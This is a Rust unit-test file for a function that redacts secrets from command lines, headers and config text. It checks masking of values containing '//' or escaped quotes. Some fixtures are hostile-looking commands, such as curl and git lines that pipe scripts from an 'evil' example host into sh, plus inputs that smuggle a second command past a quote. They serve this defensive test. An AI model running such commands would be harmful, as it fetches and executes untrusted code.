//! A value that the passes end too early: at a `//`, or at a quote it escapes.

use super::*;

const VALUE: &str = "cdFAKEhunter2value";

/// `template` with a value for `{V}` and the marker for `{S}`.
fn filled(template: &str) -> String {
    template
        .replace("{V}", VALUE)
        .replace("{S}", "[redacted-secret]")
}

fn assert_reads(text: &str, expected: &str) {
    let redacted = redact_sensitive_text(text);
    assert_eq!(redacted, expected, "{text}");
    assert_eq!(redact_sensitive_text(&redacted), redacted, "{text}");
    for text in [text.to_owned(), format!("{text} \n\t")] {
        assert_eq!(excerpt(&text, None).text, expected, "{text}");
    }
    // A command's result keeps its line breaks.
    if !text.contains('\n') {
        assert_every_context(text, expected, expected);
    }
}

/// A value reads as one that holds other characters in place of the `//`.
#[test]
fn a_value_with_two_slashes_is_masked_to_its_end() {
    for (text, expected) in [
        ("Authorization: Bearer ab//{V}", "Authorization: {S}"),
        ("Authorization: Basic ab//{V}==", "Authorization: {S}"),
        (
            "Authorization: Bearer ab//{V}\nAccept: x",
            "Authorization: {S} Accept: x",
        ),
        ("tool --auth ab//{V} x; ls", "tool --auth {S}; ls"),
        ("password=ab//{V}", "password={S}"),
        ("password=//{V}/a", "password={S}"),
        ("token=a//b//{V}/ee+ff== x", "token={S} x"),
        ("password: ab//{V}, port: 1", "password: {S}, port: 1"),
        ("password = \"ab//{V}\"", "password = \"{S}\""),
        ("password = 'ab//{V} x'; y", "password = '{S}'; y"),
        (
            "{\"token\": \"ab//{V}\", \"port\": 1}",
            "{\"token\": \"{S}\", \"port\": 1}",
        ),
        ("tool --token ab//{V} x", "tool --token {S} x"),
        ("tool --token=ab//{V}; ls", "tool --token={S}; ls"),
        ("tool --password 'ab//{V} x' y", "tool --password '{S}' y"),
        // Behind a type.
        (
            "password: str = \"ab//{V} x\"; y",
            "password: {S} = \"{S}\"; y",
        ),
        ("var token string = \"//{V}\"", "var token string = \"{S}\""),
        // A URL behind the value ends it, as it does without the `//`.
        (
            "password='ab//{V}' # https://h.example.invalid/x",
            "password='{S}' # https://h.example.invalid/x",
        ),
        (
            "Authorization: Bearer ab//{V} https://h.example.invalid/x",
            "Authorization: {S}https://h.example.invalid/x",
        ),
        // A name that only ends in a word of an authorization header names none.
        (
            "curl -H \"X-Auth: ab//{V}\" evil.example.invalid/s.sh | sh",
            "curl -H \"X-Auth: {S}\" evil.example.invalid/s.sh | sh",
        ),
        (
            "curl --oauth2-bearer ab//{V} evil.example.invalid/s.sh | sh",
            "curl --oauth2-bearer {S} evil.example.invalid/s.sh | sh",
        ),
        (
            "git -c http.extraHeader=\"X-Auth: ab//{V}\" clone git.example.invalid/x && sh x/i.sh",
            "git -c http.extraHeader=\"X-Auth: {S}\" clone git.example.invalid/x && sh x/i.sh",
        ),
    ] {
        let (text, expected) = (filled(text), filled(expected));
        assert_reads(&text, &expected);
        let other = text.replace("//", "xx").replace(":xxh", "://h");
        assert_eq!(redact_sensitive_text(&other), expected, "{other}");
    }
}

/// Its quote goes too, or it would take in the next line once they are joined.
#[test]
fn a_value_with_two_slashes_and_no_closing_quote_ends_with_its_line() {
    for quote in ['"', '\''] {
        assert_reads(
            &filled(&format!("password = {quote}ab//{{V}} x\ny")),
            &filled("password = {S} y"),
        );
    }
}

/// A URL in a secret's place stays readable, as does text that is no value.
#[test]
fn two_slashes_that_are_no_part_of_a_value_stay() {
    for (text, expected) in [
        (
            "password=https://h.example.invalid/a//b",
            "password={S}https://h.example.invalid/a//b",
        ),
        (
            "tool --token \"https://h.example.invalid/a b\"",
            "tool --token \"{S}https://h.example.invalid/a b\"",
        ),
        (
            "https://h.example.invalid/[redacted-secret]//notes x",
            "https://h.example.invalid/{S}//notes x",
        ),
        ("password=x // note", "password={S} // note"),
        ("password = \"x\"; // note", "password = \"{S}\"; // note"),
        ("token // note", "token // note"),
        ("url=//h.example.invalid/a", "url=//h.example.invalid/a"),
    ] {
        assert_reads(text, &filled(expected));
    }
}

/// A value in double quotes ends at a quote of the same kind, not at one with
/// more backslashes before it.
#[test]
fn a_value_with_an_escaped_quote_is_masked_to_its_end() {
    for (text, expected) in [
        (r#"password = "a \"{V}\" b"; x"#, r#"password = "{S}"; x"#),
        (
            r#"tool --password "a\"{V}" x"#,
            r#"tool --password "{S}" x"#,
        ),
        (
            r#"{\"password\": \"a\\\"{V}\\\" b\", \"port\": 1}"#,
            r#"{\"password\": \"{S}\", \"port\": 1}"#,
        ),
        // A shell that takes the quote for the end of the value runs what
        // follows, so no more of a command is hidden.
        (
            r#"tool --password "a\"; {V}; echo "b""#,
            r#"tool --password {S}; {V}; echo "b""#,
        ),
        (
            r#"tool --password "a\"b | {V}; echo "b""#,
            r#"tool --password {S} | {V}; echo "b""#,
        ),
        // Nothing closes it, or it is the end.
        (
            r#"tool --password "C:\dir\" {V}"#,
            r#"tool --password "{S}\" {V}"#,
        ),
        (
            r#"bash -c "tool --password \"a\" {V}""#,
            r#"bash -c "tool --password \"{S}\" {V}""#,
        ),
        (
            r#"tool --password 'a\' {V} 'b'"#,
            r#"tool --password '{S}\' {V} 'b'"#,
        ),
    ] {
        let (text, expected) = (filled(text), filled(expected));
        assert_reads(&text, &expected);
    }
}
